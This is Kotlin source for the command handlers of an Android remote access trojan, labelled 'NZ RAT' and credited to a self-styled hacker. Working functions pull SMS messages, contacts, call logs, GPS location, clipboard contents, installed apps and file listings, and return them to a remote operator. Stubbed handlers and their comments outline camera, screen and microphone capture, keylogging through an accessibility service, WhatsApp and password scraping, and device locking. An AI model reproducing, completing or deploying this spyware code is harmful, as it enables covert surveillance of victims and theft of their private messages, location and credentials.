/**
 * NZ RAT Software - Command Handlers
 * Developer: Nawab Zada Hacker ☠️🦅
 *
 * Stub implementations for each remote command.
 * Full implementations require the corresponding Android permissions
 * and careful handling of Android version differences.
 */

package com.nzrat.client

import android.content.Context
import android.content.pm.PackageManager
import android.database.Cursor
import android.provider.ContactsContract
import android.provider.CallLog
import android.provider.Telephony
import android.location.LocationManager
import android.media.MediaRecorder
import android.os.Vibrator
import android.widget.Toast
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import java.io.File

object CommandHandler {

    fun getSms(ctx: Context, callback: (String) -> Unit) {
        try {
            val cursor: Cursor? = ctx.contentResolver.query(
                Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 100"
            )
            val sb = StringBuilder()
            cursor?.use {
                while (it.moveToNext()) {
                    val addr = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))
                    val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY))
                    val date = it.getLong(it.getColumnIndexOrThrow(Telephony.Sms.DATE))
                    sb.appendLine("[$date] $addr: $body")
                }
            }
            callback(sb.toString().ifEmpty { "No SMS found" })
        } catch (e: Exception) {
            callback("Error: ${e.message}")
        }
    }

    fun getContacts(ctx: Context, callback: (String) -> Unit) {
        try {
            val cursor = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null, null, null, null
            )
            val sb = StringBuilder()
            cursor?.use {
                while (it.moveToNext()) {
                    val name = it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                    val num = it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                    sb.appendLine("$name : $num")
                }
            }
            callback(sb.toString().ifEmpty { "No contacts" })
        } catch (e: Exception) {
            callback("Error: ${e.message}")
        }
    }

    fun getCallLogs(ctx: Context, callback: (String) -> Unit) {
        try {
            val cursor = ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI, null, null, null, "date DESC LIMIT 50"
            )
            val sb = StringBuilder()
            cursor?.use {
                while (it.moveToNext()) {
                    val num = it.getString(it.getColumnIndexOrThrow(CallLog.Calls.NUMBER))
                    val type = it.getInt(it.getColumnIndexOrThrow(CallLog.Calls.TYPE))
                    val date = it.getLong(it.getColumnIndexOrThrow(CallLog.Calls.DATE))
                    val typeStr = when (type) {
                        CallLog.Calls.INCOMING_TYPE -> "IN"
                        CallLog.Calls.OUTGOING_TYPE -> "OUT"
                        CallLog.Calls.MISSED_TYPE -> "MISSED"
                        else -> "?"
                    }
                    sb.appendLine("[$typeStr] $num @ $date")
                }
            }
            callback(sb.toString().ifEmpty { "No call logs" })
        } catch (e: Exception) {
            callback("Error: ${e.message}")
        }
    }

    fun getLocation(ctx: Context, callback: (String) -> Unit) {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc != null) {
                callback("Lat: ${loc.latitude}, Lng: ${loc.longitude}\nhttps://maps.google.com/?q=${loc.latitude},${loc.longitude}")
            } else {
                callback("Location unavailable")
            }
        } catch (e: Exception) {
            callback("Error: ${e.message}")
        }
    }

    fun getInstalledApps(ctx: Context, callback: (String) -> Unit) {
        try {
            val pm = ctx.packageManager
            val apps = pm.getInstalledApplications(PackageManager.GET_META_DATA)
            val sb = StringBuilder()
            apps.forEach { app ->
                sb.appendLine(pm.getApplicationLabel(app).toString() + " (${app.packageName})")
            }
            callback(sb.toString())
        } catch (e: Exception) {
            callback("Error: ${e.message}")
        }
    }

    fun captureScreen(ctx: Context, callback: (String) -> Unit) {
        // Requires MediaProjection API (user consent on first use)
        // or AccessibilityService screenshot (Android 9+)
        // Full implementation needed in production
        callback("SCREEN_CAPTURE_STUB_BASE64")
    }

    fun captureCamera(ctx: Context, front: Boolean, callback: (String) -> Unit) {
        // Use CameraX or Camera2 API, capture single frame, encode JPEG to base64
        callback("CAMERA_STUB_BASE64")
    }

    fun getClipboard(ctx: Context, callback: (String) -> Unit) {
        try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
            val text = cm.primaryClip?.getItemAt(0)?.text?.toString() ?: "Empty"
            callback(text)
        } catch (e: Exception) {
            callback("Error: ${e.message}")
        }
    }

    fun listFiles(ctx: Context, callback: (String) -> Unit) {
        try {
            val dir = File("/sdcard/")
            val files = dir.listFiles()?.take(100)?.joinToString("\n") { it.name } ?: "Empty"
            callback(files)
        } catch (e: Exception) {
            callback("Error: ${e.message}")
        }
    }

    fun getKeylogs(ctx: Context, callback: (String) -> Unit) {
        // Requires AccessibilityService with TYPE_VIEW_TEXT_CHANGED
        callback("Keylog data requires Accessibility Service")
    }

    fun getWhatsApp(ctx: Context, callback: (String) -> Unit) {
        // WhatsApp data is encrypted; limited access without root
        callback("WhatsApp data requires root or Accessibility scraping")
    }

    fun getPasswords(ctx: Context, callback: (String) -> Unit) {
        // Browser passwords need Accessibility or root
        callback("Password extraction requires Accessibility Service")
    }

    fun getNotifications(ctx: Context, callback: (String) -> Unit) {
        // Requires NotificationListenerService
        callback("Notifications require NotificationListenerService")
    }

    fun recordMic(ctx: Context, callback: (String) -> Unit) {
        // MediaRecorder short clip -> base64
        callback("Mic recording stub")
    }

    fun vibrate(ctx: Context, callback: () -> Unit) {
        try {
            val v = ctx.getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
            v.vibrate(500)
        } catch (_: Exception) {}
        callback()
    }

    fun lockScreen(ctx: Context, callback: () -> Unit) {
        try {
            val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            // Requires Device Admin active
            // dpm.lockNow()
        } catch (_: Exception) {}
        callback()
    }

    fun showToast(ctx: Context, msg: String, callback: () -> Unit) {
        Toast.makeText(ctx, msg, Toast.LENGTH_LONG).show()
        callback()
    }
}
